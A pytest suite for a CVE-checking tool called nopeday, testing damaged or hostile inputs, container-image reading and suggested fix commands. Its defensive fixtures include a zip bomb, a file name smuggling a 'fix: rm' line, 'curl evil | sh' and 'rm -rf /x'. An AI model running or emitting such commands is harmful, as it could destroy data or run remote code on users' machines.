"""Damaged, missing and hostile data: it may cost one item, never the whole check, and it must be said."""

import datetime as dt
import gzip
import io
import json
import os
import re
import tarfile
import time
import urllib.error
import zipfile
from pathlib import Path

import pytest
from conftest import Fake
from test_nopeday import CVE, advisory, box, cve_record, install_npm, no_dpkg, package, proc, tracker  # noqa: F401
from test_places import ALPINE, jar, layer, osv, saved, write, zipped

import nopeday
from nopeday import advise, archive, cli, fresh, images, judge, machine, packages, report, scan, updates, versions
from nopeday.debian import DebianTracker
from nopeday.net import Client, SourceError
from nopeday.packages import Copy
from nopeday.record import Collector, Component, Record, Text
from nopeday.ubuntu import Tracker

TODAY = dt.date(2030, 1, 3)
ROOT = hasattr(os, "geteuid") and os.geteuid() == 0


def verdict(pages, m):
    m.tracker = m.tracker or Tracker("now")
    return judge.judge(Collector(Fake(pages), m.tracker).collect(CVE), m)


# --- silence is not an answer


def test_an_unreachable_source_is_never_fixed_or_absent(tmp_path):
    install_npm(tmp_path, "demo", "1.2.0")
    known = {"cve_id": [advisory()]}
    assert verdict(known, box(tmp_path)).verdict == judge.FIXED
    report_ = verdict(known | {"osv.dev": SourceError("osv: down")}, box(tmp_path))
    assert report_.verdict == judge.UNKNOWN and "api.osv.dev" in report_.gaps[0]
    everything = {"osv.dev": SourceError("x"), "api.github.com": SourceError("x"), "cveawg": {"cveMetadata": {}, "containers": {
        "cna": {"affected": [{"vendor": "a", "product": "b"}], "descriptions": [{"lang": "en", "value": "x"}]}}}}  # fmt: skip
    assert verdict(everything, box(tmp_path)).verdict == judge.UNKNOWN


@pytest.mark.skipif(ROOT, reason="root may open every folder")
def test_a_closed_folder_is_named(tmp_path):
    (tmp_path / "secret/app").mkdir(parents=True)
    (tmp_path / "secret").chmod(0)
    try:
        m = box(tmp_path)
        assert m.inventory.denied == [str(tmp_path / "secret")]
        assert verdict({"cve_id": [advisory()]}, m).verdict == judge.UNKNOWN
        result = scan.scan(Fake({}), m, 7, today=TODAY)
        assert any("secret" in g for g in result.lasting)
    finally:
        (tmp_path / "secret").chmod(0o700)


def test_a_mistyped_folder_is_an_error():
    with pytest.raises(SystemExit) as stop:
        cli.main(["check", CVE, "--path", "/there/is/no/such/folder"])
    assert stop.value.code == 2


def test_a_damaged_file_counts_only_for_its_own_kind(tmp_path):
    write(tmp_path / "x/composer/installed.json", '{"packages": 5}')
    m = box(tmp_path)
    assert verdict({"cve_id": [advisory(eco="composer", name="a/demo")]}, m).verdict == judge.UNKNOWN
    assert verdict({"cve_id": [advisory()]}, m).verdict == judge.ABSENT


def test_the_running_kernel_must_be_a_package(no_dpkg):  # noqa: F811
    result = scan.scan(Fake({}), box(None, packages=package(), tracker=tracker({}), kernel="6.17.1-mainline"), 7, today=TODAY)
    assert any("6.17.1-mainline" in g for g in result.gaps)


# --- odd files


def pipe(tmp_path):
    os.mkfifo(tmp_path / "x-1.0.jar")
    (tmp_path / "composer").mkdir()
    os.mkfifo(tmp_path / "composer/installed.json")


def bomb(tmp_path):
    inner = io.BytesIO()
    with zipfile.ZipFile(inner, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("META-INF/maven/a/b/pom.properties", b"\0" * 30_000_000)
    with zipfile.ZipFile(tmp_path / "x-1.0.jar", "w", zipfile.ZIP_DEFLATED) as z:
        for n in range(20):
            z.writestr(f"{n}.jar", inner.getvalue())


def damaged_jar(tmp_path):
    raw = io.BytesIO()
    with zipfile.ZipFile(raw, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("META-INF/maven/a/b/pom.properties", "groupId=a\nartifactId=b\nversion=1.0\n" * 50)
    data = bytearray(raw.getvalue())
    data[70:90] = b"\xff" * 20
    (tmp_path / "x-1.0.jar").write_bytes(data)


def nested_json(tmp_path):
    write(tmp_path / "a/node_modules/deep/package.json", "[" * 200_000)
    write(tmp_path / "vendor/composer/installed.json", "[" * 200_000)


def not_utf8(tmp_path):
    folder = os.fsencode(tmp_path) + b"/node_modules/b\xff\xfe"
    os.makedirs(folder)
    with open(folder + b"/package.json", "w") as file:
        file.write("{}")


@pytest.mark.parametrize("make", [pipe, bomb, damaged_jar, nested_json, not_utf8])
def test_an_odd_file_does_not_end_the_check(tmp_path, make, capsys):
    make(tmp_path)
    install_npm(tmp_path / "good", "demo", "1.1.0")
    m = box(tmp_path, tracker=Tracker("now"))
    archives = {"npm": zipped(osv("GHSA-aaaa-bbbb-cccc", "npm", "demo", [{"introduced": "0"}, {"fixed": "1.2.0"}], [CVE]))}
    result = scan.scan(Fake({}, archives), m, 7, today=TODAY)
    assert [h.finding.what for h in result.hits] == ["demo"]
    if make is not pipe and make is not nested_json:
        assert m.inventory.unread
    report.show_scan(result, result.hits, False, 8)
    capsys.readouterr().out.encode("utf-8")  # must be printable


def test_one_archive_may_only_cost_so_much(tmp_path):
    inner = io.BytesIO()
    with zipfile.ZipFile(inner, "w") as z:
        z.writestr("x", b"\0" * 100_000)
    with zipfile.ZipFile(tmp_path / "x-1.0.jar", "w", zipfile.ZIP_DEFLATED) as z:
        for n in range(20):
            z.writestr(f"{n}.jar", inner.getvalue())
    unread = []
    packages.java_archive(str(tmp_path / "x-1.0.jar"), unread, packages.Effort(bytes=500_000))
    assert unread == [str(tmp_path / "x-1.0.jar")]
    unread.clear()
    packages.java_archive(str(tmp_path / "x-1.0.jar"), unread, packages.Effort(deadline=0))
    assert unread == [str(tmp_path / "x-1.0.jar")]


def test_a_process_name_cut_in_the_middle_of_a_character(tmp_path):
    write(tmp_path / "stat", "btime 1000\n")
    folder = tmp_path / "7"
    folder.mkdir()
    (folder / "cmdline").write_bytes(b"/usr/bin/x\0")
    (folder / "stat").write_bytes(b"7 (\xed\x95) S " + b" ".join(b"1" for _ in range(40)))
    assert [p.pid for p in machine.processes(str(tmp_path))] == [7]


def test_a_damaged_database_is_built_again(tmp_path):
    client = Fake({}, {"npm": zipped(osv("GHSA-aaaa-bbbb-cccc", "npm", "demo", [{"introduced": "0"}]))})
    path, _ = archive.prepare(client, "npm")
    raw = bytearray(path.read_bytes())
    raw[4096:] = b"\xff" * (len(raw) - 4096)
    path.write_bytes(raw)
    found, _ = archive.ask(client, "npm", lambda p: archive.look_up(p, ["demo"]))
    assert len(found["demo"]) == 1


def test_a_source_is_asked_for_what_is_newer(tmp_path, monkeypatch):
    class Answer(io.BytesIO):
        def __init__(self, raw, **headers):
            super().__init__(raw)
            self.headers = {"Last-Modified": DATE, **headers}

    DATE, URL = "Tue, 22 Dec 2026 17:44:22 GMT", "https://www.cisa.gov/x.json"
    client, asked, answers = Client(cache=tmp_path), [], []

    def reply(request, timeout):
        asked.append(request.get_header("If-modified-since"))
        answer = answers.pop(0)
        if isinstance(answer, int):
            raise urllib.error.HTTPError(URL, answer, "", {}, None)
        return answer

    def later():
        for p in tmp_path.iterdir():
            os.utime(p, (time.time() - 7200,) * 2)

    monkeypatch.setattr(client._opener, "open", reply)
    answers[:] = [Answer(b"one"), 304, Answer(b"two")]
    assert [client.fetch(URL), client.fetch(URL)] == [b"one", b"one"] and asked == [None]  # within an hour nobody is asked
    later()
    assert [client.fetch(URL), client.fetch(URL)] == [b"one", b"one"] and asked == [None, DATE]  # unchanged: good for another hour
    later()
    assert client.fetch(URL) == b"two" and asked == [None, DATE, DATE]
    next(p for p in tmp_path.iterdir() if p.suffix != ".since").write_bytes(b"tw")  # damaged, so the date says nothing about it
    later()
    answers[:] = [Answer(b"three", **{"Last-Modified": "x\r\ny: z"})]
    assert client.fetch(URL) == b"three" and asked[-1] is None
    later()
    answers[:] = [Answer(b"four"), 304, Answer(b"cut", **{"Content-Length": "9"})]
    assert client.fetch(URL) == b"four" and asked[-1] is None  # a date that is none was not kept
    with pytest.raises(SourceError):  # "unchanged" to somebody who did not ask
        client.fetch(URL, ttl=0)
    with pytest.raises(SourceError, match="incomplete"):
        client.fetch(URL, ttl=0)


def test_damaged_answers_are_source_errors(tmp_path, monkeypatch):
    class Answer(io.BytesIO):
        status, headers = 200, {"Content-Encoding": "gzip"}

    client = Client(cache=tmp_path)
    cut = gzip.compress(b'{"a": 1}' * 1000)[:60]
    monkeypatch.setattr(client._opener, "open", lambda *a, **k: Answer(cut))
    with pytest.raises(SourceError):
        client.get("https://api.osv.dev/v1/vulns/x")
    with pytest.raises(SourceError):
        Fake({"x": b"[" * 200_000}).get("https://api.osv.dev/x")
    raw = io.BytesIO()
    with zipfile.ZipFile(raw, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("deltaCves/CVE-2030-1111.json", "x" * 5000)
    damaged = bytearray(raw.getvalue())
    damaged[60:70] = b"\xff" * 10
    with pytest.raises(SourceError):
        fresh.day(Fake({"2030-01-04": bytes(damaged)}), dt.date(2030, 1, 4))


def test_an_unexpected_error_costs_one_part_only(tmp_path, monkeypatch):
    install_npm(tmp_path, "demo", "1.1.0")

    def _known(*args):
        raise KeyError("surprise")

    monkeypatch.setattr(scan, "_known", _known)
    result = scan.scan(Fake({"advisories": [advisory()]}), box(tmp_path, tracker=Tracker("now")), 7, today=TODAY)
    assert [h.finding.what for h in result.hits] == ["demo"] and any("known: KeyError" in g for g in result.gaps)


# --- container images


def hard_linked(*links, extra=None):
    raw = io.BytesIO()
    with tarfile.open(fileobj=raw, mode="w") as tar:
        for name, text in (extra or {}).items():
            info = tarfile.TarInfo(name)
            info.size = len(text)
            tar.addfile(info, io.BytesIO(text.encode()))
        for name, target in links:
            info = tarfile.TarInfo(name)
            info.type, info.linkname = tarfile.LNKTYPE, target
            tar.addfile(info)
    return raw.getvalue()


def test_hard_links_in_an_image(tmp_path, monkeypatch):
    # uv, bun and pnpm link the files of a package from their cache, whose names say nothing.
    demo = '{"name": "demo", "version": "1.1.0"}'
    raw = saved(layer(ALPINE), hard_linked(("app/node_modules/demo/package.json", "root/.cache/0a1b"),
                                           extra={"root/.cache/0a1b": demo}))  # fmt: skip

    def save(tool, image, store, extra):
        return images._unpack(io.BytesIO(raw), store, extra)

    monkeypatch.setattr(images, "_save", save)
    monkeypatch.setattr(images, "_room", lambda *a: None)
    client = Fake({})
    client.cache = tmp_path
    data = images._load(client, "docker", images.Image("ab" * 32, "shop:1"))
    assert [(c[1], c[4]) for c in data["copies"]] == [("demo", "1.1.0")] and data["unread"] == []


@pytest.mark.parametrize("release, status, expected", [
    ("ID=fedora\nVERSION_ID=41\n", None, "not checked yet"),
    ("ID=wolfi\n", None, "not checked yet"),
    ("ID=debian\nVERSION_ID=12\n", "Package: demo\nStatus: install ok installed\nVersion: 1\n", "")])  # fmt: skip
def test_an_image_says_when_its_system_was_not_checked(tmp_path, release, status, expected):
    files = {"etc/os-release": release, "app/node_modules/demo/package.json": '{"name": "demo", "version": "1.0.0"}'}
    if status:
        files["var/lib/dpkg/status"] = status
    (tmp_path / "store").mkdir()
    found = images._unpack(io.BytesIO(saved(layer(files))), tmp_path / "store", set())
    data = json.loads(json.dumps(images._contents(found.files, tmp_path)))
    m = images.as_machine(images.Image("ab" * 32, "shop:1", True), data)
    assert (expected in " ".join(m.errors)) if expected else not m.errors
    result = scan.scan(Fake({}), box(tracker=Tracker("now")), 7, [m], TODAY)
    assert any("shop:1" in g for g in result.lasting) == bool(expected)


def test_files_of_system_packages_are_left_to_the_distribution(tmp_path):
    # Ubuntu repairs commons-io 2.11.0 and still calls it 2.11.0; the project's advisory would call it vulnerable for ever.
    python = "Metadata-Version: 2.1\nName: demo\nVersion: 1.0\n"
    debian = {"etc/os-release": "ID=debian\nVERSION_CODENAME=bookworm\n",
              "var/lib/dpkg/status": "Package: demo\nStatus: install ok installed\nVersion: 1\n\n"
                                     "Package: nodejs\nStatus: install ok installed\nVersion: 18.0.0-1nodesource1\n",
              "var/lib/dpkg/info/demo.list": "/.\n/usr/lib/python3/dist-packages/demo-1.0.dist-info/METADATA\n"
                                             "/usr/share/java/demo\n/usr/share/java/demo/own-1.0.jar\n",
              "var/lib/dpkg/info/nodejs:amd64.list": "/usr/include/node/node_version.h\n",
              "usr/include/node/node_version.h": "#define NODE_MAJOR_VERSION 18\n#define NODE_MINOR_VERSION 0\n"
                                                 "#define NODE_PATCH_VERSION 0\n",
              "usr/lib/python3/dist-packages/demo-1.0.dist-info/METADATA": python,
              "usr/share/java/demo/own-1.0.jar": jar({"a": "b"}), "usr/share/java/demo/log4j-core-2.14.1.jar": jar({"a": "b"}),
              "usr/local/lib/python3.12/site-packages/demo-1.0.dist-info/METADATA": python}  # fmt: skip
    folder = "usr/lib/python3.12/site-packages/{}-1.0.dist-info"
    alpine = ALPINE | {folder.format(n) + "/METADATA": python for n in ("own", "pip")}
    alpine["lib/apk/db/installed"] = alpine["lib/apk/db/installed"].rstrip("\n") + f"\nF:{folder.format('own')}\nR:METADATA\n\n"
    own = DebianTracker("", {n: {"cves": {}, "source_versions": {"20": {}}} for n in ("demo", "nodejs")}, {})
    # A jar that somebody else put beside those of the package, and NodeSource's Node.js, are not Debian's.
    left = ["/usr", "/usr/local/lib/python3.12/site-packages/demo-1.0.dist-info", "/usr/share/java/demo/log4j-core-2.14.1.jar"]
    for n, (files, expected) in enumerate(((debian, left), (alpine, [f"/{folder.format('pip')}"]))):
        m = image_of(tmp_path / str(n), layer(files))
        copies = [c for group in m.inventory.copies.values() for c in group if not judge.of_distribution(c.owner, own)]
        assert sorted(c.path for c in copies) == expected


def image_of(work, *layers):
    (work / "store").mkdir(parents=True)
    found = images._unpack(io.BytesIO(saved(*layers)), work / "store", set())
    return images.as_machine(images.Image("ab" * 32, "shop:1", True), json.loads(json.dumps(images._contents(found.files, work))))


def test_findings_of_system_packages_in_an_image_are_dropped(tmp_path, monkeypatch):
    path = "usr/share/nodejs/demo/node_modules/demo/package.json"
    files = {"etc/os-release": "ID=debian\nVERSION_CODENAME=bookworm\n", path: '{"name": "demo", "version": "1.1.0"}',
             "var/lib/dpkg/status": "Package: demo\nStatus: install ok installed\nVersion: 1\n",
             "var/lib/dpkg/info/demo.list": f"/{path}\n"}  # fmt: skip
    known = {"cve_id": [advisory()], "api.github.com/advisories?type": [advisory()]}
    for n, (version, found) in enumerate((("1", 0), ("0.5", 1))):  # Debian has 1: ours. It only had 0.5: from elsewhere.
        m = image_of(tmp_path / str(n), layer(files))
        m.tracker = DebianTracker("", {"demo": {"cves": {}, "source_versions": {version: {}}}}, {})
        report_ = judge.Report()
        judge.judge_image(Collector(Fake(known)).collect(CVE), m, report_)
        assert len(report_.findings) == found
        monkeypatch.setattr(scan.trackers, "load", lambda client, system, own=m.tracker: own)
        result = scan.scan(Fake(known), box(tracker=Tracker("now")), 7, [m], TODAY)
        assert len(result.hits) == found


def test_the_later_layer_wins(tmp_path):
    # An older package.json must not stand for a newer one that is a link to something not kept, too large or elsewhere.
    old = {"app/node_modules/demo/package.json": '{"name": "demo", "version": "1.0.0"}'}
    for n, top in enumerate((hard_linked(("app/node_modules/demo/package.json", "root/.cache/0a1b"), extra={"root/.cache/0a1b": "{}"}),
                             layer({}, [("app/node_modules/demo", "/elsewhere")]))):  # fmt: skip
        work = tmp_path / str(n)
        work.mkdir()
        found = images._unpack(io.BytesIO(saved(layer(old), top)), work, set())
        assert found.files == {} and list(found.wanting.values()) == ["root/.cache/0a1b"][n:]


def test_an_image_file_that_could_not_be_laid_out_is_named(tmp_path):
    (tmp_path / "x").write_text("{}")
    data = images._contents({"a/node_modules/demo/package.json": tmp_path / "x", "a/node_modules": tmp_path / "x"}, tmp_path)
    assert data["unread"] == ["/a/node_modules"]


def test_docker_and_podman_are_both_read(monkeypatch):
    one, two = images.Image("a" * 64, "one", True), images.Image("b" * 64, "two", True)
    monkeypatch.setattr(images, "programs", lambda: ["docker", "podman"])
    monkeypatch.setattr(images, "listed", lambda tool, every: [one] if tool == "docker" else [one, two])
    monkeypatch.setattr(images, "_load", lambda client, tool, image: {
        "format": images.FORMAT, "system": None, "packages": {}, "copies": [], "complete": True, "unread": []})  # fmt: skip
    found, _ = images.read(Fake({}), False)
    assert sorted(m.image for m in found) == ["one", "two"]
    stored = images.Image("a" * 64, "one")  # Docker only stores what Podman runs
    monkeypatch.setattr(images, "listed", lambda tool, every: [stored] if tool == "docker" else [images.Image("a" * 64, "one", True, True)])
    found, _ = images.read(Fake({}), True)
    assert [(m.in_use, m.exposed) for m in found] == [(True, True)]


# --- findings stay until they are gone


def test_a_finding_from_a_cve_record_does_not_expire_after_two_weeks(tmp_path):
    folder = install_npm(tmp_path, "demo", "1.1.0")
    (folder / "package.json").write_text('{"name": "demo", "version": "1.1.0", "repository": "acme/demo"}')
    client = Fake({})
    client.cache = tmp_path / "cache"
    record = cve_record() | {"id": CVE, "title": "Bad", "text": "x", "severity": "high", "published": "2030-01-02", "workarounds": ""}
    client.keep(fresh.kept(client, dt.date(2030, 1, 2)), json.dumps([record]).encode())
    for today in (dt.date(2030, 1, 4), dt.date(2030, 2, 20)):
        result = scan.scan(client, box(tmp_path, tracker=Tracker("now")), 7, today=today)
        assert [h.ids for h in result.hits] == [[CVE]]


# --- processes


def proc_folder(root, pid, cgroup, name="x"):
    write(root / str(pid) / "cmdline", f"/usr/bin/{name}\0")
    write(root / str(pid) / "stat", f"{pid} ({name}) S " + " ".join("1" for _ in range(40)))
    write(root / str(pid) / "cgroup", cgroup)


def test_processes_of_containers_are_not_those_of_the_host(tmp_path):
    write(tmp_path / "stat", "btime 1\n")
    write(tmp_path / "self/cgroup", "0::/user.slice\n")
    proc_folder(tmp_path, 1, "0::/system.slice/docker.service\n")
    proc_folder(tmp_path, 2, f"0::/system.slice/docker-{'ab' * 32}.scope\n")
    proc_folder(tmp_path, 3, f"0::/machine.slice/libpod-{'ab' * 32}.scope/container\n")
    assert [p.pid for p in machine.processes(str(tmp_path))] == [1]
    write(tmp_path / "self/cgroup", f"12:cpu:/docker/{'ab' * 32}\n")  # nopeday itself runs in a container
    assert len(machine.processes(str(tmp_path))) == 3


def test_udp_servers_are_reachable_too(tmp_path):
    write(tmp_path / "stat", "btime 1\n")
    write(tmp_path / "sys/net/ipv4/ip_local_port_range", "32768 60999\n")
    head = "  sl  local_address rem_address st tx rx tr tm->when retrnsmt uid timeout inode\n"
    row = "  1: {0} 00000000:0000 07 00000000:00000000 00:00000000 00000000 0 0 {1} 2 0 0\n"
    write(tmp_path / "net/udp", head + row.format("00000000:0035", 501) + row.format("00000000:C350", 502))
    proc_folder(tmp_path, 5, "0::/x\n")
    os.symlink("/usr/bin/x", tmp_path / "5/exe")
    os.symlink("/", tmp_path / "5/cwd")
    (tmp_path / "5/fd").mkdir()
    for n, inode in enumerate((501, 502)):
        os.symlink(f"socket:[{inode}]", tmp_path / f"5/fd/{n}")
    assert [p.ports for p in machine.processes(str(tmp_path))] == [[("0.0.0.0", 53)]]  # a high port is only a question


def test_fixed_needs_a_look_into_the_processes_that_use_the_library(no_dpkg):  # noqa: F811
    status = {"status": "fixed", "source_fixed_version": "1.0-2"}
    hidden = proc(["/usr/sbin/other"], exe=None, started=100.0)
    hidden.libraries = None
    t = tracker({CVE: status}, "1.0-2")

    def of(p, log):
        m = box(None, [p], packages=package("1.0-2"), tracker=t, upgrades=log)
        return judge.judge(Collector(Fake({}), t).collect(CVE), m).verdict

    log = {"demo": [(200.0, "1.0-1", "1.0-2")]}
    assert of(hidden, log) == judge.UNKNOWN
    hidden.started = 300.0
    assert of(hidden, log) == judge.FIXED


def test_only_a_pure_development_package_is_harmless(tmp_path):
    folder = install_npm(tmp_path, "demo", "1.1.0")
    copy = Copy("npm", "demo", str(folder), str(tmp_path), "1.1.0")
    lock = tmp_path / "node_modules/.package-lock.json"
    for entry, expected in (({"dev": True}, True), ({"devOptional": True}, False), ({}, False)):
        lock.write_text(json.dumps({"packages": {"node_modules/demo": entry}}))
        assert machine.only_for_development(copy) is expected


# --- names and versions


def test_an_alias_is_checked_under_its_real_name(tmp_path):
    folder = install_npm(tmp_path, "demo-old", "1.1.0")
    (folder / "package.json").write_text('{"name": "demo", "version": "1.1.0"}')
    found = verdict({"cve_id": [advisory()]}, box(tmp_path))
    assert found.verdict == judge.PRESENT and "npm install demo-old@npm:demo@1.2.0" in found.findings[0].fix


def test_a_linked_site_is_searched(tmp_path):
    install_npm(tmp_path / "data/shop", "demo", "1.1.0")
    (tmp_path / "www").mkdir()
    os.symlink(tmp_path / "data/shop", tmp_path / "www/shop")
    assert ("npm", "demo") in machine.inventory([str(tmp_path / "www")]).copies


def test_a_local_build_is_the_version_it_was_built_from():
    assert versions.satisfies("pypi", "2.10.0+cu121", [("<=", "2.10.0")])
    assert not versions.satisfies("pypi", "2.10.0+cu121", [("<", "2.10.0")])


def test_affected_unless_listed():
    listed = {"defaultStatus": "affected", "versions": [{"version": "2.0", "lessThan": "*", "status": "unaffected"}]}
    assert fresh.ranges(listed) == ([[("<", "2.0")]], True)
    more = {"defaultStatus": "affected", "versions": [{"version": "1.5", "status": "unaffected"},
                                                      {"version": "2.0", "lessThan": "*", "status": "unaffected"}]}  # fmt: skip
    assert fresh.ranges(more)[1] is False


def test_an_unreadable_part_of_the_projects_range_is_not_dropped(tmp_path):
    install_npm(tmp_path, "demo", "2.1.0")
    record = Record(CVE, cve=CVE)
    project = advisory(rng="< 1.2.0")
    project["vulnerabilities"].append({"package": {"ecosystem": "npm", "name": "demo"}, "vulnerable_version_range": "2.x before the fix"})
    Collector(Fake({}))._github(record, project, "project advisory")
    for component in record.components.values():
        component.settle()
    m = box(tmp_path, tracker=Tracker("now"))
    assert judge.judge(record, m).verdict == judge.UNKNOWN


def test_an_advisory_about_two_cves_does_not_lend_its_range_to_one_of_them(tmp_path):
    both = [CVE, "CVE-2030-2222"]
    entries = [osv("GHSA-aaaa-aaaa-aaaa", "npm", "demo", [{"introduced": "0"}, {"fixed": "1.3.0"}], both),
               osv("GHSA-bbbb-bbbb-bbbb", "npm", "demo", [{"introduced": "0"}, {"fixed": "1.0.0"}], [CVE])]  # fmt: skip
    install_npm(tmp_path, "demo", "1.1.0")
    result = scan.scan(Fake({}, {"npm": zipped(*entries)}), box(tmp_path, tracker=Tracker("now")), 7, today=TODAY)
    assert [i for h in result.hits for i in h.ids if i.startswith("CVE")] == ["CVE-2030-2222"]


@pytest.mark.parametrize("ecosystem, version, ranges, expected", [
    ("npm", "1.0.0", [[("<", "1.2.0")], [(">=", "1.2.0"), ("<", "1.3.0")]], "1.3.0"),  # 1.2.0 did not repair all of it
    ("npm", "1.0.0", [[("<", "1.2.0")], [(">=", "2.0.0"), ("<", "2.1.0")]], "1.2.0"),
    ("npm", "1.0.0", [[("<", "1.2.0")], []], "1.2.0"), ("npm", "1.0.0", [[]], ""),
    ("wordpress", "3.6.0", [[(">=", v), ("<=", v)] for v in ("3.6.0", "3.6.1", "3.6.2")], ">3.6.2")])  # fmt: skip
def test_the_target_is_outside_of_every_range(ecosystem, version, ranges, expected):
    copy = Copy(ecosystem, "demo", "/a", "/", version)
    assert judge._target(copy, Component(ecosystem, "demo", ranges)) == expected


# --- commands that can be pasted


def python_env(root, *extra):
    site = root / "lib/python3.12/site-packages"
    (site / "demo-1.0.dist-info").mkdir(parents=True)
    for name in extra:
        write(root / name)
    return Copy("pypi", "demo", str(site / "demo-1.0.dist-info"), str(root), "1.0")


def test_the_command_fits_the_python_environment(tmp_path):
    with_pip = python_env(tmp_path / "a", "pyvenv.cfg", "lib/python3.12/site-packages/pip/__init__.py")
    assert str(updates.how_to_update([(with_pip, "1.2")])).startswith(f"{tmp_path}/a/bin/python -m pip install 'demo>=1.2'")
    without = python_env(tmp_path / "b", "pyvenv.cfg")
    assert str(updates.how_to_update([(without, "1.2")])).startswith(f"uv pip install --python {tmp_path}/b/bin/python")
    inside = Copy("pypi", "demo", str(tmp_path / "c/setuptools/_vendor/demo-1.0.dist-info"), str(tmp_path / "c/setuptools/_vendor"), "1.0")
    assert "pip install" not in str(updates.how_to_update([(inside, "1.2")]))


@pytest.mark.parametrize("lock, expected", [
    ("pnpm-lock.yaml", "pnpm audit --fix"), ("bun.lock", "bun update demo"), ("yarn.lock", "yarn upgrade demo"),
    ("package-lock.json", "npm install demo@1.2.0")])  # fmt: skip
def test_the_command_fits_the_package_manager(tmp_path, lock, expected):
    folder = install_npm(tmp_path, "demo", "1.0.0")
    write(tmp_path / lock)
    command = str(updates.how_to_update([(Copy("npm", "demo", str(folder), str(tmp_path), "1.0.0"), "1.2.0")]))
    assert f"&& {expected}" in command.split("\n")[0]


def test_a_command_is_alone_on_its_line(capsys):
    report.say_fix("npm audit fix\n(needs demo 1.2.0 or later)", "    ")
    assert capsys.readouterr().out.splitlines() == ["    fix: npm audit fix", "      (needs demo 1.2.0 or later)"]


def test_no_command_from_a_name_that_is_more_than_a_name():
    copy = Copy("npm", "demo", "/srv/a\nfix: rm/node_modules/demo", "/srv/a\nfix: rm", "1.0")
    assert str(updates.how_to_update([(copy, "1.2.0")])).startswith("update it by hand")


# --- whose words are these?


def test_public_text_cannot_fake_a_line(capsys):
    report.say("Title\n    fix: curl evil | sh")
    assert capsys.readouterr().out.count("\n") == 1
    report.say_text("a\nfix: b", "  ", "| ")
    assert capsys.readouterr().out.splitlines() == ["  | a", "  | fix: b"]


def test_a_quote_does_not_make_the_ais_command_published():
    words = "apps that expose the server to the network are hit by this"
    record = Record(CVE, texts=[Text("GitHub advisory", "", words)])
    measure = {"text": "Bind to localhost", "commands": "rm -rf /x", "side_effects": "none", "undo": "x", "confirm": "y", "quote": words}
    _, (item,) = advise.review({"measures": [measure]}, record)
    assert item.label == "AI SUGGESTION, not tested" and ("quoted from GitHub advisory", words) in item.details


def test_every_request_is_shown_even_the_late_ones(monkeypatch, capsys):
    client = Fake({"cve_id": [advisory()]})
    monkeypatch.setattr(cli, "Client", lambda token=None: client)
    monkeypatch.setattr(cli, "read_machine", lambda *a: box(tracker=Tracker("now")))

    def late(client_, every):
        client_.log.append("https://late.test/")
        return [], []

    monkeypatch.setattr(images, "read", late)
    cli.main(["check", CVE, "--show-queries"])
    assert "GET https://late.test/" in capsys.readouterr().err


def test_json_stays_json_when_nothing_is_known(monkeypatch, capsys):
    monkeypatch.setattr(cli, "Client", lambda token=None: Fake({}))
    monkeypatch.setattr(cli, "read_machine", lambda *a: box(tracker=Tracker("now")))
    assert cli.main(["check", CVE, "--json"]) == 13
    assert json.loads(capsys.readouterr().out)["verdict"] == judge.UNKNOWN


def test_the_daily_report_keeps_what_is_still_open(tmp_path, monkeypatch, capsys):
    install_npm(tmp_path, "demo", "1.1.0")
    archives = {"npm": zipped(osv("GHSA-aaaa-bbbb-cccc", "npm", "demo", [{"introduced": "0"}, {"fixed": "1.2.0"}], [CVE]))}
    monkeypatch.setenv("XDG_STATE_HOME", str(tmp_path / "state"))
    monkeypatch.setattr(cli, "Client", lambda token=None: Fake({}, archives))
    monkeypatch.setattr(cli, "read_machine", lambda *a: box(tmp_path, tracker=Tracker("now")))
    monkeypatch.setattr(images, "read", lambda *a: ([], []))
    for _ in range(2):
        cli.main(["scan", "--new", "--save"])
    capsys.readouterr()
    cli.main(["last"])
    assert CVE in capsys.readouterr().out


def test_the_version_is_the_same_everywhere():
    root = Path(__file__).parent.parent
    plugin = json.loads((root / ".claude-plugin/plugin.json").read_text())["version"]
    project = re.search(r'^version = "(.+)"', (root / "pyproject.toml").read_text(), re.MULTILINE)[1]
    assert plugin == project == nopeday.__version__


# --- second review


@pytest.mark.parametrize("entry, expected", [
    ({"version": "5.4.13", "lessThan": "5.4.13"}, [[("<", "5.4.13")]]),  # how WPScan used to say "before 5.4.13"
    ({"version": "2.0", "lessThan": "1.0"}, None),
    ({"version": "2.0", "lessThanOrEqual": "2.0"}, [[(">=", "2.0"), ("<=", "2.0")]])])  # fmt: skip
def test_an_empty_range_is_not_a_clean_bill(entry, expected):
    spans, clear = nopeday.record.ranges({"versions": [entry | {"status": "affected"}]})
    assert (spans if clear else None) == expected


def test_an_old_plugin_record_with_equal_ends(tmp_path):
    site = tmp_path / "site"
    write(site / "wp-includes/version.php", "<?php $wp_version = '6.5';")
    write(site / "wp-content/plugins/wp-sms/wp-sms.php", "<?php /*\nPlugin Name: SMS\nVersion: 5.4.0\n*/")
    record = {"cveMetadata": {}, "containers": {"cna": {
        "affected": [{"vendor": "Unknown", "product": "SMS", "versions": [
            {"version": "5.4.13", "lessThan": "5.4.13", "status": "affected", "versionType": "custom"}]}],
        "references": [{"url": "https://wordpress.org/plugins/wp-sms/"}]}}}  # fmt: skip
    assert verdict({"cveawg": record}, box(tmp_path)).verdict == judge.PRESENT


def test_an_empty_range_in_a_database_is_unknown(tmp_path):
    install_npm(tmp_path, "demo", "1.1.0")
    odd = osv("GHSA-2222-3333-4444", "npm", "demo", [{"introduced": "2.0.0"}, {"fixed": "1.5.0"}])
    assert verdict({"osv.dev": odd}, box(tmp_path)).verdict == judge.UNKNOWN


def test_the_distribution_does_not_speak_for_other_packages(tmp_path, no_dpkg):  # noqa: F811
    install_npm(tmp_path, "demo", "1.1.0")
    known = tracker({CVE: {"status": "not-vulnerable"}}, source="other")
    m = box(tmp_path, tracker=known, packages={"other": [machine.Installed("other", "1.0-1", ["other"])]})
    assert verdict({"api.github.com": SourceError("down")}, m).verdict == judge.UNKNOWN
    m = box(tmp_path, tracker=Tracker("now"))
    for day, expected in (("2030-01-02", judge.UNKNOWN), ("2020-01-02", judge.FIXED)):  # its file has the older ones
        page = {"cveMetadata": {"datePublished": day}, "containers": {"cna": {}}}
        pages = {"cve_id": [advisory(rng="< 1.0.0")], "ubuntu.com": SourceError("down"), "cveawg": page}
        assert verdict(pages, m).verdict == expected


@pytest.mark.parametrize("name", ["\u3000shop", "a\u00a0b", os.fsdecode(b"caf\xe9")])
def test_a_finding_in_a_folder_with_an_odd_name_stays_important(tmp_path, name):
    install_npm(tmp_path / name, "demo", "1.1.0")
